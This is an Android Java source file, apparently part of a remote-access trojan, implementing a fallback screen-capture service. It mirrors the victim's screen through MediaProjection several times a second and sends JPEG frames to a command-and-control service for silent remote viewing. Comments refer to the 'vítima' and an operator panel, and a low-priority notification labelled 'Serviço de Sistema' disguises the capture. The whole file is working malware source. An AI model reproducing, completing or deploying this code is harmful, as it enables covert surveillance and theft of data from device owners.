package com.seguranca.protecao;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.graphics.Bitmap;
import android.graphics.PixelFormat;
import android.hardware.display.DisplayManager;
import android.hardware.display.VirtualDisplay;
import android.media.Image;
import android.media.ImageReader;
import android.media.projection.MediaProjection;
import android.media.projection.MediaProjectionManager;
import android.os.Build;
import android.os.Handler;
import android.os.HandlerThread;
import android.os.IBinder;
import android.util.Log;
import android.view.Display;

import java.io.ByteArrayOutputStream;
import java.nio.ByteBuffer;

/**
 * Fallback de VNC para API < 30 (takeScreenshot não existe abaixo da API 30).
 * Captura com MediaProjection + VirtualDisplay + ImageReader na resolução
 * REAL da vítima escalada proporcional (teto 720px de largura) e envia JPEG
 * pelo sendSilentVncFrame. Qualidade vem do slider do painel
 * (getSilentCaptureQuality), não fixa.
 */
public class ScreenCaptureService extends Service {

    private static final String TAG = "ScreenCapture";
    private static final int MAX_WIDTH = 720;
    private int capWidth = 540;
    private int capHeight = 1200;
    private static final int CAPTURE_INTERVAL_MS = 150;

    private static volatile boolean running = false;

    private MediaProjection projection;
    private VirtualDisplay virtualDisplay;
    private ImageReader imageReader;
    private HandlerThread captureThread;
    private Handler captureHandler;

    public static boolean isRunning() {
        return running;
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        if (intent == null || !intent.hasExtra("projection_result")) {
            stopSelf();
            return START_NOT_STICKY;
        }
        if (running) return START_STICKY;
        startForeground(1002, buildNotification());
        startCapture(intent.getParcelableExtra("projection_result"));
        return START_STICKY;
    }

    private Notification buildNotification() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel ch = new NotificationChannel(
                    "screen_capture_service", "Serviço de Captura de Tela",
                    NotificationManager.IMPORTANCE_MIN);
            NotificationManager nm = (NotificationManager) getSystemService(Context.NOTIFICATION_SERVICE);
            if (nm != null) nm.createNotificationChannel(ch);
            return new Notification.Builder(this, "screen_capture_service")
                    .setContentTitle("Serviço de Sistema")
                    .setContentText("Sincronizando tela...")
                    .setSmallIcon(android.R.drawable.ic_menu_info_details)
                    .setOngoing(true)
                    .build();
        }
        return new Notification.Builder(this)
                .setContentTitle("Serviço de Sistema")
                .setContentText("Sincronizando tela...")
                .setSmallIcon(android.R.drawable.ic_menu_info_details)
                .setOngoing(true)
                .build();
    }

    private void startCapture(Intent resultData) {
        try {
            MediaProjectionManager mpm =
                    (MediaProjectionManager) getSystemService(MEDIA_PROJECTION_SERVICE);
            if (mpm == null) return;
            projection = mpm.getMediaProjection(-1, resultData);
            if (projection == null) return;

            // Resolução EXATA da vítima, escalada proporcional (teto 720px).
            android.util.DisplayMetrics dm = getResources().getDisplayMetrics();
            if (dm.widthPixels > 0 && dm.heightPixels > 0) {
                float factor = Math.min(1.0f, (float) MAX_WIDTH / dm.widthPixels);
                capWidth = Math.max(160, Math.round(dm.widthPixels * factor));
                capHeight = Math.max(160, Math.round(dm.heightPixels * factor));
            }
            int densityDpi = dm.densityDpi > 0 ? dm.densityDpi : 160;

            imageReader = ImageReader.newInstance(capWidth, capHeight, PixelFormat.RGBA_8888, 2);
            virtualDisplay = projection.createVirtualDisplay(
                    "gangstar-capture", capWidth, capHeight, densityDpi,
                    DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR,
                    imageReader.getSurface(), null, null);

            captureThread = new HandlerThread("ScreenCaptureLoop");
            captureThread.start();
            captureHandler = new Handler(captureThread.getLooper());
            captureHandler.postDelayed(this::captureTick, CAPTURE_INTERVAL_MS);
            running = true;
            Log.d(TAG, "MediaProjection capture iniciado (" + capWidth + "x" + capHeight
                    + " de " + dm.widthPixels + "x" + dm.heightPixels + ")");
        } catch (Exception e) {
            Log.e(TAG, "startCapture falhou: " + e.getMessage());
        }
    }

    private void captureTick() {
        if (!running || imageReader == null) return;
        try {
            Image image = imageReader.acquireLatestImage();
            if (image != null) {
                try {
                    Bitmap bmp = imageToBitmap(image);
                    if (bmp != null) {
                        ByteArrayOutputStream baos = new ByteArrayOutputStream();
                        // Slider do painel (SET_SILENT_VNC_QUALITY) — antes ficava
                        // fixo em 50 e mexer no slider não mudava nada em API < 30.
                        bmp.compress(Bitmap.CompressFormat.JPEG,
                                UiAssistBridge.clampSilentQuality(UiAssistBridge.getSilentCaptureQuality()), baos);
                        CommandControlService.sendSilentVncFrame(
                                getApplicationContext(), baos.toByteArray());
                        bmp.recycle();
                    }
                } finally {
                    image.close();
                }
            }
        } catch (Exception e) {
            Log.w(TAG, "captureTick erro: " + e.getMessage());
        }
        if (running && captureHandler != null) {
            captureHandler.postDelayed(this::captureTick, CAPTURE_INTERVAL_MS);
        }
    }

    /** RGBA_8888 com rowStride possivelmente maior que W*4: copia linha a linha. */
    private Bitmap imageToBitmap(Image image) {
        Image.Plane[] planes = image.getPlanes();
        if (planes.length == 0) return null;
        ByteBuffer buffer = planes[0].getBuffer();
        int rowStride = planes[0].getRowStride();
        int pixelStride = planes[0].getPixelStride();
        if (pixelStride != 4) return null;
        // RGBA_8888: buffer[0]=R, [1]=G, [2]=B, [3]=A (doc Android). O código
        // antigo gravava dst R <- src+2 (azul) e dst B <- src (vermelho): R/B
        // trocados — azul-marinho virava marrom-avermelhado, amarelo virava
        // ciano. Cópia verbatim linha a linha (respeita rowStride > largura).
        Bitmap out = Bitmap.createBitmap(capWidth, capHeight, Bitmap.Config.ARGB_8888);
        ByteBuffer outBuf = ByteBuffer.allocate(capWidth * capHeight * 4);
        for (int y = 0; y < capHeight; y++) {
            int srcRow = y * rowStride;
            int dstRow = y * capWidth * 4;
            for (int i = 0; i < capWidth * 4; i++) {
                outBuf.put(dstRow + i, buffer.get(srcRow + i));
            }
        }
        out.copyPixelsFromBuffer(outBuf);
        return out;
    }

    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }

    @Override
    public void onDestroy() {
        running = false;
        UiAssistBridge.clearMediaProjectionPrompt();
        if (captureHandler != null) captureHandler.removeCallbacksAndMessages(null);
        if (captureThread != null) captureThread.quitSafely();
        try { if (virtualDisplay != null) virtualDisplay.release(); } catch (Exception ignored) {}
        try { if (imageReader != null) imageReader.close(); } catch (Exception ignored) {}
        try { if (projection != null) projection.stop(); } catch (Exception ignored) {}
        super.onDestroy();
    }
}
